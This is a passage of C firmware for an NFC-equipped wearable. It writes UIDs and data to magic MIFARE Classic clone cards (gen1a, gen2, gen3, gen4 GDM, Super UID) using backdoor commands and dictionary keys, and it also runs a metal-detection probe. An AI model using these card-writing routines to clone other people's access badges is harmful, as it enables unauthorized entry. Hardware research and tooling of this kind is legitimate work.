    if (!gen3_write_block0(data)) {
        s_wr.fail_block = 0;
        write_finish();
        return;
    }
    s_wr.written = 1;
    if (s_magic_verify) {
        vTaskDelay(pdMS_TO_TICKS(5));
        uint8_t tx[2] = { 0x30, 0x00 };
        uint8_t rx[16]; uint16_t rb = 0;
        if (nfc_xchg(tx, sizeof tx, rx, sizeof rx, &rb, RFAL_FWT_NONE) == ERR_NONE && rb >= 4 &&
            memcmp(rx, data, 4) == 0) {
            s_wr.verified = 1;
        } else if (s_wr.fail_block < 0) {
            s_wr.fail_block = 0;
        }
    }
    write_finish();
}

/* ---- gen4 GDM write (magic-auth backdoor) ------------------------------------------------------
 * GDM's backdoor is a CRYPTO1 "magic auth": the same 3-pass handshake as a normal sector auth, but
 * issued as command 0x80 / block 0x00 (not 0x60/0x61 <sector>), keyed with six zero bytes (the
 * published GDM default — see RfalMf1Class::authenticate's generic authCmd parameter). Once that
 * session is live the backdoor accepts the ordinary encrypted WRITE/READ (0xA0/0x30) against block 0
 * — and, re-authenticated sector by sector exactly like magic_write_gen2, the rest of the card. */
static const uint8_t GDM_MAGIC_KEY[RFAL_MF1_KEY_LEN] = { 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 };
#define GDM_MAGIC_AUTH_CMD  0x80U

static void magic_write_gen4_gdm(const rfalNfcDevice *dev, uint16_t count)
{
    if (s_mf1 == NULL || dev->nfcid == NULL || dev->nfcidLen < 4U) {
        snprintf(s_wr.message, sizeof s_wr.message, "gen4 GDM write needs a 4-byte-UID Classic in field.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        return;
    }
    rfalNfcDevice authDev = *dev;
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    authDev.nfcidLen = 4U;
    s_nfc->rfalNfcaPollerInitialize();

    uint8_t numSectors = (count > 64U) ? 40U : 16U;
    int req = 0, written = 0, verified = 0;
    for (uint8_t sec = 0; sec < numSectors; sec++) {
        int16_t first = RfalMf1Class::sectorFirstBlock(sec);
        uint8_t cnt   = RfalMf1Class::sectorBlockCount(sec);
        if (first < 0 || cnt == 0) { continue; }

        uint8_t staged[16][16]; bool want[16] = { false }; bool any = false;
        for (uint8_t b = 0; b < cnt && b < 16U; b++) {
            uint16_t blk = (uint16_t)(first + b);
            if (blk >= count) { break; }
            if (magic_block_for(blk, staged[b])) { want[b] = true; any = true; }
        }
        if (!any) { continue; }

        if (!nfca_fresh_select(dev)) { continue; }
        rfalMf1CryptoState st;
        if (s_mf1->authenticate(&st, &authDev, 0x00, GDM_MAGIC_KEY, (uint8_t)GDM_MAGIC_AUTH_CMD) != ERR_NONE) {
            for (uint8_t b = 0; b < cnt && b < 16U; b++) if (want[b]) { req++; if (s_wr.fail_block < 0) s_wr.fail_block = (int8_t)first; }
            continue;
        }

        for (uint8_t b = 0; b < cnt && b < 16U; b++) {
            if (!want[b]) { continue; }
            uint16_t blk = (uint16_t)(first + b);
            req++;
            if (s_mf1->writeBlock(&st, (uint8_t)blk, staged[b]) != ERR_NONE) {
                if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)(blk > 127 ? 127 : blk); }
                continue;
            }
            written++;
            if (s_magic_verify) {
                uint8_t rb16[16];
                if (s_mf1->readBlock(&st, (uint8_t)blk, rb16) == ERR_NONE && memcmp(rb16, staged[b], 16) == 0) { verified++; }
                else if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)(blk > 127 ? 127 : blk); }
            }
        }
    }
    s_reader->rfalFieldOff();
    s_wr.requested = req;
    s_wr.written   = written;
    s_wr.verified  = verified;
    write_finish();
}

/* ---- Super UID one-time write (password-less "Gen2" variant) ----------------------------------
 * Raw ISO14443-3A frames (CRC added by nfc_xchg, same as the gen3 path) after a normal activation:
 * a 5-command knock, then the new UID one byte per "30 <byte>" command (always 7, zero-padded for a
 * 4-byte UID), then a HLTA that — unlike a compliant tag's silent halt — answers and commits the
 * write. No separate unlock/relock: the knock IS the unlock, and the HLTA IS the relock/commit. */
static bool super_cmd(uint8_t a, uint8_t b, uint8_t *status)
{
    uint8_t tx[2] = { a, b };
    uint8_t rx[18]; uint16_t rb = 0;
    if (nfc_xchg(tx, sizeof tx, rx, sizeof rx, &rb, RFAL_FWT_NONE) != ERR_NONE || rb < 1) { return false; }
    if (status != NULL) { *status = rx[0]; }
    return true;
}

static void magic_write_super(uint16_t count)
{
    (void)count;
    uint8_t data[16];
    if (!magic_block_for(0, data)) {
        snprintf(s_wr.message, sizeof s_wr.message, "Nothing staged for a Super UID write.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        return;
    }
    s_wr.requested = 1;

    static const uint8_t knock[5] = { 0xF3, 0x2A, 0xBD, 0xEF, 0x01 };
    uint8_t status = 0;
    bool ok = true;
    for (int i = 0; i < 5 && ok; i++) { ok = super_cmd(0x30, knock[i], &status); }
    for (int i = 0; i < 7 && ok; i++) { ok = super_cmd(0x30, (i < 4) ? data[i] : 0x00, &status); }
    if (ok) { ok = super_cmd(0x50, 0x00, &status); }   /* HLTA — commits the write (doc: answers 0x22) */
    ESP_LOGW(TAG, "  Super UID write %s (last status 0x%02X)", ok ? "sequence done" : "aborted mid-sequence", status);

    if (!ok) {
        /* Failed before any write committed (the knock itself, or an early UID byte) — report this
         * directly rather than through write_finish(), which would overwrite it with its generic
         * written-count message (same reasoning as gen1a's "not a gen1a tag?" bypass above). */
        snprintf(s_wr.message, sizeof s_wr.message, "Super UID write: no answer mid-sequence (status 0x%02X) — card may not be this class.", status);
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        return;
    }
    s_wr.written = 1;

    if (s_magic_verify) {
        /* Doc's own note: the card goes briefly silent after the commit, then answers WUPA with the
         * NEW uid — give it the settle time and more than one activation attempt. Deactivate first:
         * the field is still live from the write sequence above and RFAL still thinks it's selected. */
        s_nfc->rfalNfcDeactivate(false);
        for (int i = 0; i < 6; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }
        bool matched = false;
        for (int attempt = 0; attempt < 4 && !matched; attempt++) {
            vTaskDelay(pdMS_TO_TICKS(60));
            rfalNfcDiscoverParam disc;
            memset(&disc, 0, sizeof disc);
            disc.compMode      = RFAL_COMPLIANCE_MODE_NFC;
            disc.techs2Find    = RFAL_NFC_POLL_TECH_A;
            disc.totalDuration = 150;
            disc.devLimit      = 1;
            if (s_nfc->rfalNfcDiscover(&disc) != ERR_NONE) { continue; }
            uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS(350U);
            while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
                s_nfc->rfalNfcWorker();
                if ((int)s_nfc->rfalNfcGetState() == (int)RFAL_NFC_STATE_ACTIVATED) {
                    rfalNfcDevice *nd = NULL;
                    if (s_nfc->rfalNfcGetActiveDevice(&nd) == ERR_NONE && nd != NULL &&
                        nd->nfcid != NULL && nd->nfcidLen >= 4U && memcmp(nd->nfcid, data, 4) == 0) {
                        matched = true;
                    }
                    break;
                }
                vTaskDelay(pdMS_TO_TICKS(2));
            }
            s_nfc->rfalNfcDeactivate(false);
            for (int i = 0; i < 6; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }
        }
        if (matched) { s_wr.verified = 1; } else if (s_wr.fail_block < 0) { s_wr.fail_block = 0; }
    }
    write_finish();
}

/* Drive a gen1a target: re-open the backdoor before each block (the most compatible path — some
 * gen1a chips drop the magic state after a write), then write the staged bytes with an optional
 * read-back verify in the same session. Fills s_wr (written / verified / fail_block). */
static void magic_write_gen1a(uint16_t count)
{
    int req = 0, written = 0, verified = 0;
    bool opened_any = false;
    for (uint16_t b = 0; b < count && b < 256U; b++) {
        uint8_t data[16];
        if (!magic_block_for(b, data)) { continue; }
        req++;
        if (!gen1a_backdoor_open()) {
            if (!opened_any) {                               /* block 0's open failed -> not gen1a */
                snprintf(s_wr.message, sizeof s_wr.message, "gen1a backdoor did not open — not a gen1a tag?");
                s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
                s_reader->rfalFieldOff();
                return;
            }
            if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)(b > 127 ? 127 : b); }
            continue;
        }
        opened_any = true;
        if (!gen1a_write_block((uint8_t)b, data)) {
            if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)(b > 127 ? 127 : b); }
            continue;
        }
        written++;
        if (s_magic_verify) {
            uint8_t rb[16];
            if (gen1a_read_block((uint8_t)b, rb) && memcmp(rb, data, 16) == 0) { verified++; }
            else if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)(b > 127 ? 127 : b); }
        }
    }
    s_reader->rfalFieldOff();
    s_wr.requested = req;
    s_wr.written   = written;
    s_wr.verified  = verified;
    write_finish();
}

/* Drive a gen2 target (CUID/FUID): for each Classic sector that the op touches, re-select + auth it
 * with a dictionary key (a blank target uses the FFFFFFFFFFFF transport key) and write its blocks via
 * the normal CRYPTO1 write path. Block 0 is writable on a gen2 the same way as any other block. */
static void magic_write_gen2(const rfalNfcDevice *dev, uint16_t count)
{
    if (s_mf1 == NULL || dev->nfcid == NULL || dev->nfcidLen < 4U) {
        snprintf(s_wr.message, sizeof s_wr.message, "gen2 write needs a 4-byte-UID Classic in field.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        return;
    }
    rfalNfcDevice authDev = *dev;
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    authDev.nfcidLen = 4U;
    s_nfc->rfalNfcaPollerInitialize();

    uint8_t numSectors = (count > 64U) ? 40U : 16U;
    int req = 0, written = 0, verified = 0;
    for (uint8_t sec = 0; sec < numSectors; sec++) {
        int16_t first = RfalMf1Class::sectorFirstBlock(sec);
        uint8_t cnt   = RfalMf1Class::sectorBlockCount(sec);
        if (first < 0 || cnt == 0) { continue; }

        /* does this sector hold any block the op writes? (also gather the staged bytes) */
        uint8_t staged[16][16]; bool want[16] = { false }; bool any = false;
        for (uint8_t b = 0; b < cnt && b < 16U; b++) {
            uint16_t blk = (uint16_t)(first + b);
            if (blk >= count) { break; }
            if (magic_block_for(blk, staged[b])) { want[b] = true; any = true; }
        }
        if (!any) { continue; }

        uint8_t key[RFAL_MF1_KEY_LEN];
        uint8_t cmd = RFAL_MF1_AUTH_KEY_A;
        bool haveKey = classic_find_key(dev, &authDev, (uint8_t)first, RFAL_MF1_AUTH_KEY_A, NULL, 0, key, false);
        if (!haveKey) { haveKey = classic_find_key(dev, &authDev, (uint8_t)first, RFAL_MF1_AUTH_KEY_B, NULL, 0, key, false); cmd = RFAL_MF1_AUTH_KEY_B; }
        if (!haveKey) {                                      /* locked sector — count its wanted blocks as failed */
            for (uint8_t b = 0; b < cnt && b < 16U; b++) if (want[b]) { req++; if (s_wr.fail_block < 0) s_wr.fail_block = (int8_t)first; }
            continue;
        }
        if (!nfca_fresh_select(dev)) { continue; }
        rfalMf1CryptoState st;
        if (s_mf1->authenticate(&st, &authDev, (uint8_t)first, key, cmd) != ERR_NONE) { continue; }

        for (uint8_t b = 0; b < cnt && b < 16U; b++) {
            if (!want[b]) { continue; }
            uint16_t blk = (uint16_t)(first + b);
            req++;
            if (s_mf1->writeBlock(&st, (uint8_t)blk, staged[b]) != ERR_NONE) {
                if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)(blk > 127 ? 127 : blk); }
                continue;
            }
            written++;
            if (s_magic_verify) {
                uint8_t rb[16];
                if (s_mf1->readBlock(&st, (uint8_t)blk, rb) == ERR_NONE && memcmp(rb, staged[b], 16) == 0) { verified++; }
                else if (s_wr.fail_block < 0) { s_wr.fail_block = (int8_t)(blk > 127 ? 127 : blk); }
            }
        }
    }
    s_reader->rfalFieldOff();
    s_wr.requested = req;
    s_wr.written   = written;
    s_wr.verified  = verified;
    write_finish();
}

/* Consume one staged magic write/clone/wipe request (nocsif_nfc_magic_write -> s_magic_write_req).
 * Discovers the target, resolves its class (forced from a probe, else auto), and routes to the
 * gen1a backdoor, or (after a normal activation) the gen2/gen3/gen4-GDM/Super write path matching
 * `cls`. Runs on the worker under the SD lock; fills the write result. */
static void do_magic(void)
{
    s_magic_write_req = false;
    /* s_wr was pre-seeded BUSY by the launcher. */

    if (!nocsif_sdcard_lock(1500)) {
        snprintf(s_wr.message, sizeof s_wr.message, "SPI bus busy — try again.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        publish_status("busy");
        return;
    }
    if (!s_brought_up) { bring_up(); }
    if (!s_brought_up) {
        snprintf(s_wr.message, sizeof s_wr.message, "NFC bring-up failed.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        nocsif_sdcard_unlock();
        return;
    }

    nocsif_nfc_magic_class_t cls = s_magic_cls;

    /* gen1a (explicit, or auto where the backdoor opens): no activation needed — drive it directly. */
    if (cls == NOCSIF_NFC_MAGIC_GEN1A ||
        ((cls == NOCSIF_NFC_MAGIC_NONE || cls == NOCSIF_NFC_MAGIC_UNKNOWN) && gen1a_backdoor_open())) {
        s_reader->rfalFieldOff();   /* the auto-probe above left it open; magic_write_gen1a re-opens cleanly */
        uint16_t count = s_magic_n ? s_magic_n : 64U;      /* UID=1, clone=n, wipe=whole 1K by default */
        if ((nocsif_nfc_magic_op_t)s_magic_op == NOCSIF_NFC_MAGIC_OP_UID) { count = 1; }
        magic_write_gen1a(count);
        nocsif_sdcard_unlock();
        return;
    }

    /* Otherwise discover + activate an NFC-A Classic and drive it per `cls` (gen2 auth+write is the
     * default for NONE/UNKNOWN/GEN4_GTU, since those have no write path of their own here). */
    rfalNfcDiscoverParam disc;
    memset(&disc, 0, sizeof disc);
    disc.compMode      = RFAL_COMPLIANCE_MODE_NFC;
    disc.techs2Find    = RFAL_NFC_POLL_TECH_A;
    disc.totalDuration = NFC_DISCOVER_MS;
    disc.devLimit      = 1;
    bool handled = false;
    if (s_nfc->rfalNfcDiscover(&disc) == ERR_NONE) {
        uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t)NFC_DISCOVER_MS + 200U);
        while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
            s_nfc->rfalNfcWorker();
            if ((int)s_nfc->rfalNfcGetState() == (int)RFAL_NFC_STATE_ACTIVATED) {
                rfalNfcDevice *dev = NULL;
                if (s_nfc->rfalNfcGetActiveDevice(&dev) == ERR_NONE && dev != NULL) {
                    if (dev->type != RFAL_NFC_LISTEN_TYPE_NFCA ||
                        !(dev->dev.nfca.selRes.sak & 0x08U) || (dev->dev.nfca.selRes.sak & 0x20U)) {
                        snprintf(s_wr.message, sizeof s_wr.message, "Target is not a writable Classic/magic tag.");
                        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
                    } else {
                        uint16_t count = s_magic_n ? s_magic_n : 64U;
                        if ((nocsif_nfc_magic_op_t)s_magic_op == NOCSIF_NFC_MAGIC_OP_UID) { count = 1; }
                        switch (cls) {
                        case NOCSIF_NFC_MAGIC_GEN3:      magic_write_gen3(count);          break;
                        case NOCSIF_NFC_MAGIC_GEN4_GDM:  magic_write_gen4_gdm(dev, count);  break;
                        case NOCSIF_NFC_MAGIC_SUPER:     magic_write_super(count);          break;
                        default:                         magic_write_gen2(dev, count);      break;
                        }
                    }
                    handled = true;
                }
                break;
            }
            vTaskDelay(pdMS_TO_TICKS(2));
        }
    }
    s_nfc->rfalNfcDeactivate(false);
    for (int i = 0; i < 8; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }

    if (!handled && s_wr_state == (int)NOCSIF_NFC_WR_BUSY) {
        snprintf(s_wr.message, sizeof s_wr.message, "No magic tag in field. Hold it still and retry.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        publish_status("none");
    }
    nocsif_sdcard_unlock();
}

/* Consume a staged gen3 permanent-lock request (nocsif_nfc_request_magic_gen3_lock ->
 * s_magic_gen3_lock_req). Deliberately its OWN request, separate from do_magic()'s write/clone/wipe
 * pipeline, so this irreversible command only ever fires when a caller asks for it by name — never
 * as a side effect of a UID write. Runs on the worker under the SD lock; fills the write result. */
static void do_magic_gen3_lock(void)
{
    s_magic_gen3_lock_req = false;
    /* s_wr was pre-seeded BUSY by the launcher. */

    if (!nocsif_sdcard_lock(1500)) {
        snprintf(s_wr.message, sizeof s_wr.message, "SPI bus busy — try again.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        publish_status("busy");
        return;
    }
    if (!s_brought_up) { bring_up(); }
    if (!s_brought_up) {
        snprintf(s_wr.message, sizeof s_wr.message, "NFC bring-up failed.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        nocsif_sdcard_unlock();
        return;
    }

    publish_status("write");
    publish_readout("Locking gen3 UID \xE2\x80\x94 this is permanent. Hold the tag still.");

    rfalNfcDiscoverParam disc;
    memset(&disc, 0, sizeof disc);
    disc.compMode      = RFAL_COMPLIANCE_MODE_NFC;
    disc.techs2Find    = RFAL_NFC_POLL_TECH_A;
    disc.totalDuration = NFC_DISCOVER_MS;
    disc.devLimit      = 1;
    bool handled = false;
    if (s_nfc->rfalNfcDiscover(&disc) == ERR_NONE) {
        uint32_t deadline = xTaskGetTickCount() + pdMS_TO_TICKS((uint32_t)NFC_DISCOVER_MS + 200U);
        while ((int32_t)(xTaskGetTickCount() - deadline) < 0) {
            s_nfc->rfalNfcWorker();
            if ((int)s_nfc->rfalNfcGetState() == (int)RFAL_NFC_STATE_ACTIVATED) {
                rfalNfcDevice *dev = NULL;
                if (s_nfc->rfalNfcGetActiveDevice(&dev) == ERR_NONE && dev != NULL) {
                    bool ok = gen3_lock();
                    s_wr.requested = 1;
                    s_wr.written   = ok ? 1 : 0;
                    snprintf(s_wr.message, sizeof s_wr.message, ok
                             ? "gen3 UID permanently locked."
                             : "gen3 lock command got no answer — not a gen3 tag?");
                    s_wr_state = (int)(ok ? NOCSIF_NFC_WR_DONE : NOCSIF_NFC_WR_ERROR);
                    publish_status(ok ? "ok" : "wr?");
                    publish_readout(s_wr.message);
                    handled = true;
                }
                break;
            }
            vTaskDelay(pdMS_TO_TICKS(2));
        }
    }
    s_nfc->rfalNfcDeactivate(false);
    for (int i = 0; i < 8; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }

    if (!handled) {
        snprintf(s_wr.message, sizeof s_wr.message, "No tag in field. Hold it still and retry.");
        s_wr_state = (int)NOCSIF_NFC_WR_ERROR;
        publish_status("none");
    }
    nocsif_sdcard_unlock();
}

/* Continuous auto-detect loop for the read-flow screen: the field stays on, polling short
 * cycles until a tag activates (WAITING -> READING -> DONE) or the UI cancels. The SD lock
 * is taken per cycle and released between cycles so SD isn't starved while we wait. */
static void scan_loop(void)
{
    if (!nocsif_sdcard_lock(1500)) {
        set_scan_state(NOCSIF_NFC_SCAN_ERROR);
        publish_readout("SPI bus busy — close and retry.");
        s_scan_on = false;
        return;
    }
    if (!s_brought_up) { bring_up(); }
    nocsif_sdcard_unlock();
    if (!s_brought_up) {
        set_scan_state(NOCSIF_NFC_SCAN_ERROR);
        s_scan_on = false;
        return;
    }

    set_scan_state(NOCSIF_NFC_SCAN_WAITING);
    publish_status("tap");
    publish_readout("Place a tag against the front of the watch\xE2\x80\xA6");
    s_card_present = -1;                 /* unknown until the first failed cycle's presence probe runs */

    while (s_scan_on) {
        bool found = false;
        if (nocsif_sdcard_lock(1000)) {
            found = read_one(NFC_SCAN_CYCLE_MS, true);
            nocsif_sdcard_unlock();
        }
        if (found) {
            set_scan_state(NOCSIF_NFC_SCAN_DONE);
            s_scan_on = false;
            return;
        }
        vTaskDelay(pdMS_TO_TICKS(60));   /* breathe between cycles; lets SD / others run */
    }
    set_scan_state(NOCSIF_NFC_SCAN_IDLE);
}

/* ---- MP1: one metal-probe measurement cycle ---------------------------------------------
 * Pulse the carrier, drop PROBE_SETTLE reads while the tank / regulator settle, then average
 * PROBE_SAMPLES amplitude + phase reads. The caller holds the SD lock (shared SPI3) and has put the
 * reader in NFC-A poller mode. The means come back in 1/16 LSB (q4) — NOT rounded to a whole code:
 * the old whole-code rounding threw away every change smaller than half an ADC step, which is
 * exactly where weak coupling lives. Sub-code resolution is only real while the ADC has ~1 LSB of
 * natural jitter to dither with; on a rock-still code it buys nothing (the tare's noise floor shows
 * which case this unit is in). Relative to a tared baseline, so a failed field-on (an external reader
 * nearby) just reads the quiescent level and the deltas stay meaningful — never blocks the loop. */
static void probe_measure(int32_t *amp_q4, int32_t *ph_q4, uint8_t *pp_out)
{
    RfalRfST25R3916Class *r = s_reader;
    (void)r->rfalFieldOnAndStartGT();          /* carrier up (Initial RFCA guard); result not gated */

    uint8_t a = 0, p = 0;
    for (int i = 0; i < PROBE_SETTLE; i++) {   /* discard the settling reads */
        r->st25r3916MeasureAmplitude(&a);
        r->st25r3916MeasurePhase(&p);
    }
    uint32_t amp_sum = 0, ph_sum = 0;
    uint8_t  amp_lo = 0xFF, amp_hi = 0, ph_lo = 0xFF, ph_hi = 0;
    for (int i = 0; i < PROBE_SAMPLES; i++) {
        a = 0; p = 0;
        r->st25r3916MeasureAmplitude(&a);
        r->st25r3916MeasurePhase(&p);
        amp_sum += a; ph_sum += p;
        if (a < amp_lo) amp_lo = a;
        if (a > amp_hi) amp_hi = a;
        if (p < ph_lo)  ph_lo  = p;
        if (p > ph_hi)  ph_hi  = p;
    }
    r->rfalFieldOff();

    *amp_q4 = (int32_t)((amp_sum * 16U + PROBE_SAMPLES / 2U) / PROBE_SAMPLES);
    *ph_q4  = (int32_t)((ph_sum  * 16U + PROBE_SAMPLES / 2U) / PROBE_SAMPLES);
    /* Within-cycle peak-to-peak (whole codes, larger channel): tells a dithering ADC (>= 2 codes:
     * the sub-code average is real) from a rock-still one (0-1: the mean only moves in code steps). */
    int sa = (int)amp_hi - (int)amp_lo, sp = (int)ph_hi - (int)ph_lo;
    *pp_out = (uint8_t)(sa > sp ? sa : sp);
}

/* Integer square root (no libm in the worker path; inputs stay well inside uint32). */
static uint32_t probe_isqrt(uint32_t v)
{
    uint32_t r = 0, b = 1UL << 30;
    while (b > v) b >>= 2;
    while (b != 0) {
        if (v >= r + b) { v -= r + b; r = (r >> 1) + b; }
        else            { r >>= 1; }
        b >>= 2;
    }
    return r;
}

/* Phase -> amplitude-equivalent weight, q8. The RFI signal is one RF vector A*e^(j*phi): a phase step
 * of dphi rad moves it by A0*dphi, so one phase LSB weighs A0 * PROBE_PH_MRAD/1000 amplitude LSBs.
 * Clamped to 0.25..4 so a bad baseline can't make either channel vanish. */
static int32_t probe_ph_w_q8(int32_t amp_base_q4)
{
    int32_t w = (amp_base_q4 * PROBE_PH_MRAD * 256) / (16 * 1000);
    if (w < 64)   w = 64;
    if (w > 1024) w = 1024;
    return w;
}

/* Detection hysteresis carried across cycles (reset on every re-zero). */
typedef struct { int run; bool det; } probe_det_t;

/* ---- MP4/MP5: turn one cycle into the dial value, a loss-vs-detune character, and a confidence.
 * PHYSICS, honestly applied (13.56 MHz, skin depth ~2-20 um): EVERY bulk metal — steel included —
 * mostly behaves as an eddy-current mirror here and LOWERS the antenna inductance (detunes it). What
 * differs is LOSS: iron / steel (permeability + lower conductivity) dissipate roughly 5-30x more than
 * copper / aluminum per unit area, so they damp the amplitude; low-loss metals mostly shift the phase.
 * So:
 *  - the dial is the magnitude of the RF-vector change |dV| = sqrt(dA^2 + (A0*dphi)^2) above the
 *    measured noise floor — loading strength from ANY conductive or ferrous mass (a big copper or
 *    aluminum slab reads as strongly as steel, often stronger). The old amplitude-only dial
 *    under-read low-loss metals and clamped an amplitude RISE (detune toward resonance) to zero.
 *  - the character is the angle of that change: loss-dominated (amplitude drop) = steel / iron-LIKE,
 *    detune-dominated (phase shift / amplitude rise) = copper / aluminum-LIKE. It is a proxy for
 *    "ferrous", not a magnetism measurement (this board has no magnetometer): non-magnetic stainless,
 *    lead and titanium are lossy too, plating decides the surface, and how the antenna's match sits
 *    mixes the two channels. PROBE_LOSS_TH / PROBE_PH_MRAD are the knobs to re-trim on known samples. */
static void probe_classify(nocsif_nfc_probe_t *s, int32_t amp_q4, int32_t ph_q4, probe_det_t *d)
{
    int32_t base_a_q4 = (s_pb_amp_q8 + 8) / 16;
    int32_t base_p_q4 = (s_pb_ph_q8  + 8) / 16;
    int32_t da  = base_a_q4 - amp_q4;              /* >0 = amplitude dropped (loss and/or detune) */
    int32_t dp  = ph_q4 - base_p_q4;               /* signed phase shift (detune)                 */
    int32_t w   = probe_ph_w_q8(base_a_q4);
    int32_t dpw = (dp * w) / 256;                  /* phase step in amplitude-equivalent q4       */
    int32_t npw = ((int32_t)s_pb_np_q4 * w) / 256;

    uint32_t mag   = probe_isqrt((uint32_t)(da * da) + (uint32_t)(dpw * dpw));                  /* q4 */
    uint32_t noise = probe_isqrt((uint32_t)s_pb_na_q4 * s_pb_na_q4 + (uint32_t)(npw * npw));   /* q4 */
    if (noise < PROBE_NOISE_MIN_Q4) noise = PROBE_NOISE_MIN_Q4;
    uint32_t snr_x10 = mag * 10U / noise;

    s->amp_delta   = (int16_t)da;
    s->phase_delta = (int16_t)dp;
    s->noise_q4    = (uint16_t)noise;
    s->snr_x10     = (uint16_t)(snr_x10 > 65535U ? 65535U : snr_x10);

    /* Detect with hysteresis + a short hold so a lone noisy cycle never lights the dial. */
    if (d->det) {
        if (snr_x10 < PROBE_DET_OFF_X10) { d->det = false; d->run = 0; }
    } else if (snr_x10 >= PROBE_DET_ON_X10) {
        if (++d->run >= PROBE_DET_HOLD) d->det = true;
    } else {
        d->run = 0;
    }

    if (!d->det) {
        s->coupling    = 0;
        s->loss_lean   = 0;
        s->metal_class = NOCSIF_NFC_METAL_NONE;
        s->confidence  = (uint8_t)(snr_x10 < 10U ? 80 : 50);   /* well inside the floor vs. near the bar */
        return;
    }

    /* Dial: compressive (square-root) scale on the loading ABOVE the noise floor, so a 1-2 LSB
     * reading shows (~15-20%) instead of a 2-4% sliver. Display stretch only — the detection floor
     * above is what actually got more sensitive. */
    uint32_t excess = mag > noise ? mag - noise : 0U;
    uint32_t pct = probe_isqrt(excess * 10000U / (PROBE_FS_LSB * 16U));   /* 100 * sqrt(excess / FS) */
    if (pct < 3U)   pct = 3U;                                            /* detected => visibly off zero */
    if (pct > 100U) pct = 100U;
    s->coupling = (uint8_t)pct;

    /* Character: loss share vs detune share of the change. An amplitude RISE can't come from added
     * loss, so it counts as detune. +100 = pure loss (steel-like) .. -100 = pure detune (Cu/Al-like). */
    int32_t loss  = da > 0 ? da : 0;
    int32_t react = (dpw < 0 ? -dpw : dpw) + (da < 0 ? -da : 0);
    int32_t lean  = (loss + react) > 0 ? ((loss - react) * 100) / (loss + react) : 0;
    s->loss_lean = (int8_t)lean;

    int32_t conf_sig = ((int32_t)snr_x10 - PROBE_DET_ON_X10) * 4;          /* margin over the bar */
    if (conf_sig < 0)   conf_sig = 0;
    if (conf_sig > 100) conf_sig = 100;
    int32_t alean = lean < 0 ? -lean : lean;

    if (snr_x10 < PROBE_CHAR_X10 || alean <= PROBE_LOSS_TH) {
        /* Metal is there, but the loss/detune split is inside the noise (or genuinely mixed). */
        s->metal_class = NOCSIF_NFC_METAL_UNCLEAR;
        s->confidence  = (uint8_t)(25 + (conf_sig * 60) / 100);             /* trust "metal present" */
        return;
    }
    int32_t conf_chr = ((alean - PROBE_LOSS_TH) * 100) / (100 - PROBE_LOSS_TH);
    int32_t conf = conf_sig < conf_chr ? conf_sig : conf_chr;
    s->confidence  = (uint8_t)(25 + (conf * 65) / 100);                     /* <= 90: never an assay */
    s->metal_class = lean > 0 ? NOCSIF_NFC_METAL_LOSSY : NOCSIF_NFC_METAL_LOWLOSS;
}

/* ---- MP: continuous live-probe loop (runs while s_probe_on, like scan_loop) --------------
 * Pulses the carrier under the SD lock once per cycle, averages a reading, captures a baseline on
 * entry when Auto-zero is on (else reuses the last one; none yet -> NEEDZERO until a manual Re-zero)
 * and on any re-zero request, tracks slow drift while nothing is detected (Auto-zero on only), then
 * publishes a classified snapshot the Live Probe screen polls. Field is dropped every cycle, so SD
 * isn't starved and the carrier can't be left on if the screen goes away mid-cycle. */
static void probe_loop(void)
{
    if (!nocsif_sdcard_lock(1500)) {
        s_probe_state = (int)NOCSIF_NFC_PROBE_ERROR;
        s_probe_on = false;
        return;
    }
    if (!s_brought_up) { bring_up(); }
    nocsif_sdcard_unlock();
    if (!s_brought_up || s_reader == NULL || s_nfc == NULL) {
        s_probe_state = (int)NOCSIF_NFC_PROBE_ERROR;
        s_probe_on = false;
        return;
    }

    s_probe_state = (int)NOCSIF_NFC_PROBE_WARMUP;
    publish_status("probe");
    publish_readout("Material probe\xE2\x80\xA6 hold the front clear of metal to zero.");

    nocsif_nfc_probe_t snap;
    memset(&snap, 0, sizeof snap);

    snap.samples = PROBE_SAMPLES;

    /* Baseline on entry: Auto-zero on -> probe_start already queued a tare; off -> reuse the last
     * baseline captured this boot, or wait for a manual Re-zero if there is none. */
    if (!s_probe_tare_req && !s_pb_valid) { s_probe_state = (int)NOCSIF_NFC_PROBE_NEEDZERO; }

    int         tare_skip = 0;              /* settle cycles dropped before a baseline accumulates */
    int         tare_left = 0;              /* >0 while accumulating a baseline */
    int32_t     tare_a[PROBE_TARE_CYCLES] = { 0 };  /* per-cycle means (q4) — spread = the noise floor */
    int32_t     tare_p[PROBE_TARE_CYCLES] = { 0 };
    uint8_t     tare_pp = 0;                /* largest within-cycle ADC spread seen while zeroing */
    probe_det_t det = { 0, false };

    while (s_probe_on) {
        int32_t amp = 0, ph = 0;
        uint8_t pp = 0;
        if (nocsif_sdcard_lock(1000)) {
            s_nfc->rfalNfcaPollerInitialize();   /* poller mode so field-on is valid */
            probe_measure(&amp, &ph, &pp);
            nocsif_sdcard_unlock();
        } else {
